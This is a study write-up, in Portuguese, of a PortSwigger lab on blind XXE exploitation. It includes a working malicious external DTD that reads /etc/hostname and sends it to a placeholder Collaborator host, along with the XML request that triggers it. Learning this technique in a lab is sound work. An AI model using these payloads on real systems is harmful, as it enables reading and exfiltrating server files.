# Lab 05 — Exploiting blind XXE to exfiltrate data using a malicious external DTD

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration
**Categoria:** XXE

## Objetivo
Exfiltrar o conteúdo de `/etc/hostname` via requisição HTTP para o Burp Collaborator, usando um DTD malicioso hospedado no exploit server do lab.

## Vulnerabilidade
Em XXE cego, não é possível ver o conteúdo de arquivos na resposta HTTP. A técnica de DTD externo contorna isso: um DTD hospedado pelo atacante encadeia entidades de parâmetro para ler um arquivo local e enviá-lo como parâmetro de URL em uma requisição HTTP para o Collaborator.

## Passos para resolver
1. No exploit server do lab, criar o arquivo `malicious.dtd` com o conteúdo abaixo.
2. Hospedar o arquivo e copiar a URL (ex.: `https://SEU-EXPLOIT-SERVER/malicious.dtd`).
3. Copiar um subdomínio do Burp Collaborator.
4. Interceptar `POST /product/stock` e enviar o payload XML.
5. Verificar no Collaborator a chegada de `/?x=CONTEUDO_DO_HOSTNAME`.

## Payload

**Arquivo malicious.dtd** (hospedar em `https://SEU-EXPLOIT-SERVER/malicious.dtd`):
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://SEU-COLLABORATOR/?x=%file;'>">
%eval;
%exfiltrate;
```

**Payload na requisição `POST /product/stock`:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://SEU-EXPLOIT-SERVER/malicious.dtd"> %xxe;]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

## Por que funciona
O `&#x25;` é a entidade HTML para o caractere `%`. Dentro de uma declaração de entidade de parâmetro em DTD, o `%` literal conflita com o parsing do DTD — por isso ele deve ser escapado como `&#x25;`. O fluxo de execução é:
1. `%xxe` carrega o DTD externo hospedado pelo atacante.
2. `%file` lê `/etc/hostname` e armazena o conteúdo.
3. `%eval` define `%exfiltrate` como entidade que faz requisição HTTP com `%file` na URL.
4. `%exfiltrate` dispara a requisição — o Collaborator recebe `/?x=NOME_DO_HOST`.
